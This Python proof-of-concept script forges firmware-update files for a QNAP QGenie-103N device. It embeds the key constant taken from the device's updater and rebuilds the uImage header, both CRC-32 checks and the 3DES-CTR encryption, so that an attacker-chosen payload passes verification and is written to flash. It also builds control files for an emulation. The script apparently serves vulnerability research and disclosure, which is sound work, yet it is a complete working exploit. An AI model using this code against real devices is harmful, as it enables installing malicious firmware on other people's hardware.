#!/usr/bin/env python3
"""B08-22 PoC: forge a firmware-update file for the QNAP QGenie-103N (EZPacket SDK, platform M2E).

Everything the device checks in an update file is unkeyed and derived from constants that ship with the firmware:

  /usr/sbin/ezpup   decode():  3DES-CTR, key = SHA-256(16-byte constant at ezpup vaddr 0x409214)[:24],
                                the first 8 bytes of the file are the CTR IV (little-endian counter), the rest is
                                the encrypted image
  /sbin/mtd         image_check(): 0x40-byte legacy uImage header: magic 0x27051956, CRC-32 of the header (CRC field
                                zeroed), header bytes 8/9 = product category / sub-category, platform string, size
                                (only for the "linux" partition)
                    image_verify(): CRC-32 of the `size` bytes that follow the header ("mtd verify")

So this script rebuilds an update file from scratch - header, both CRC-32s and the "encryption" - around any
payload we like.  No secret is needed; the device accepts the result as "verify:ok" and writes it to the
"linux" flash partition (see the README and poc/emu/).

usage: mkfw.py <out_dir> <official_recovery.bix>
  writes <out_dir>/attack.bin     forged update file: uImage header, version 0.0.1, platform M2E, payload = the
                                  vendor's own recovery image plus a marker block (attacker-chosen bytes)
          <out_dir>/attack_s.bin  small forged update file (19 KB, attacker text only, version 9.9.9) for the emulation
          <out_dir>/tampered.bin  control: same header, random payload, one ciphertext byte flipped after the
                                  CRC was computed  -> image_verify() must report "verify:failed"
          <out_dir>/badplat.bin   control: correct CRCs but platform string "XYZ" -> image_check() must reject
          <out_dir>/<name>.plain  the plaintext images (for the after-flash comparison)
Requires pycryptodome (python3 -m pip install pycryptodome).
"""
import hashlib
import os
import struct
import sys
import zlib

from Crypto.Cipher import DES3

# /usr/sbin/ezpup: strcpy(keybuf, (char *)0x409214)  -> the 16 bytes below; hash_memory(sha256, keybuf, strlen)
SECRET = bytes.fromhex("c3cf6041158cbdc3401b69977c460f12")
KEY = hashlib.sha256(SECRET).digest()[:24]          # 3DES key = first 24 bytes (des3_keysize() -> 24)
assert KEY.hex() == "55f9c10f14c53605d4052523b012248afdbad19d580fe871"

HEADER = 0x40
MAGIC_FIH = b"\x27\x05\x19\x56"   # legacy uImage magic 0x27051956 - image_check() REQUIRES it: the header is accepted only
                                # when its first 4 bytes are 27 05 19 56 (anything else: "Bad fih header due to UBoot magic number.", exit 1)
MAGIC_UIMAGE = 0x27051956
MARKER = (b"B08-22 PoC marker - this block is not part of any QNAP firmware image. "
          b"Forged update file: attacker-made fih header + CRC-32s, 3DES key from ezpup.\n")


def junk(name):
    """16 KiB of reproducible pseudo-random bytes (the files are reproducible: fixed IV, fixed payload)."""
    return hashlib.shake_256(b"B08-22 control payload " + name.encode()).digest(0x4000)


def fih_header(payload, magic=MAGIC_FIH, cat=b"P", subcat=b"1", version=(9, 9, 9), platform=b"M2E"):
    """0x40-byte header as sbin/mtd image_check() reads it: a legacy U-Boot uImage header (ih_magic, ih_hcrc, ih_time,
    ih_size, ih_load, ih_ep, ih_dcrc, ih_os/arch/type/comp, ih_name) whose ih_time bytes carry the product category,
    sub-category and version; all multi-byte fields big-endian."""
    h = bytearray(HEADER)
    h[0:4] = magic
    h[8:9] = cat                                   # prod_supercat (empty) -> prod_cat: 'P'  (libnvram defaults)
    h[9:10] = subcat                               # prod_subcat: '1'
    h[10] = (version[0] << 4) | version[1]         # major.minor
    h[11] = version[2] << 4                        # subminor (never compared with the running version)
    h[0x0c:0x10] = struct.pack(">I", len(payload))  # ih_size
    h[0x10:0x14] = struct.pack(">I", 0x80000000)   # ih_load (not checked by mtd)
    h[0x14:0x18] = struct.pack(">I", 0x8000C2F0)   # ih_ep   (not checked by mtd)
    h[0x18:0x1c] = struct.pack(">I", zlib.crc32(payload) & 0xFFFFFFFF)   # ih_dcrc: CRC-32 of the payload
    name = b"EZPacket MIPS Linux-2.6.36&" + platform   # text after '&' must equal nvram "platform"
    h[0x20:0x20 + len(name)] = name
    h[4:8] = struct.pack(">I", zlib.crc32(bytes(h)) & 0xFFFFFFFF)          # ih_hcrc: CRC-32 with this field zero
    return bytes(h)


def encrypt(plain, iv=b"B08-22Po"):
    """ezpup decode() in reverse: file = IV (8 bytes) || 3DES-CTR(key, IV) over the plaintext image.

    libtomcrypt ctr_decrypt() as ezpup calls it (ctr_start with mode 0) advances the 8-byte counter as a LITTLE-ENDIAN
    integer: byte 0 of the IV is incremented first and carries into byte 1, and so on.  Checked against the vendor
    binaries (poc/emu/l2_ezpup.sh): a file made with a big-endian counter passes only while byte 0 has not wrapped.
    """
    ecb = DES3.new(KEY, DES3.MODE_ECB)
    ctr, out = bytearray(iv), bytearray(iv)
    for i in range(0, len(plain), 8):
        ks = ecb.encrypt(bytes(ctr))
        out += bytes(a ^ b for a, b in zip(plain[i:i + 8], ks))
        for x in range(8):                       # little-endian increment of the 8-byte counter
            ctr[x] = (ctr[x] + 1) & 0xFF
            if ctr[x]:
                break
    return bytes(out)


def main():
    out, bix = sys.argv[1], sys.argv[2]
    os.makedirs(out, exist_ok=True)
    official = open(bix, "rb").read()
    assert struct.unpack(">I", official[:4])[0] == 0x27051956, "not the QGenie recovery image (uImage)"

    cases = {
        # name        header                                              payload
        "attack":    (fih_header(official + MARKER * 64), official + MARKER * 64),
        "tampered":  (None, junk("tampered")),           # header built below, CRC broken afterwards
        "badplat":   (None, junk("badplat")),
        # small forged image for the emulation (a 5 MB upload is impractically slow under TCG): attacker bytes only
        "attack_s":  (fih_header(MARKER * 128), MARKER * 128),
    }
    for name, (hdr, payload) in cases.items():
        if name == "badplat":
            hdr = fih_header(payload, platform=b"XYZ")
        elif hdr is None:
            hdr = fih_header(payload)
        plain = hdr + payload
        data = bytearray(encrypt(plain))
        if name == "tampered":
            data[8 + HEADER + 0x800] ^= 0xFF            # one ciphertext byte of the payload after the CRC was computed
        data = bytes(data)
        open(os.path.join(out, name + ".bin"), "wb").write(data)
        open(os.path.join(out, name + ".plain"), "wb").write(plain)
        print("%-9s %8d bytes  sha256 %s  md5 %s   plaintext md5 %s  (header crc 0x%08x, payload crc 0x%08x, size %d)"
              % (name + ".bin", len(data), hashlib.sha256(data).hexdigest()[:16],
                 hashlib.md5(data).hexdigest(), hashlib.md5(plain).hexdigest(),
                 struct.unpack(">I", hdr[4:8])[0], struct.unpack(">I", hdr[0x18:0x1c])[0], len(payload)))


if __name__ == "__main__":
    main()
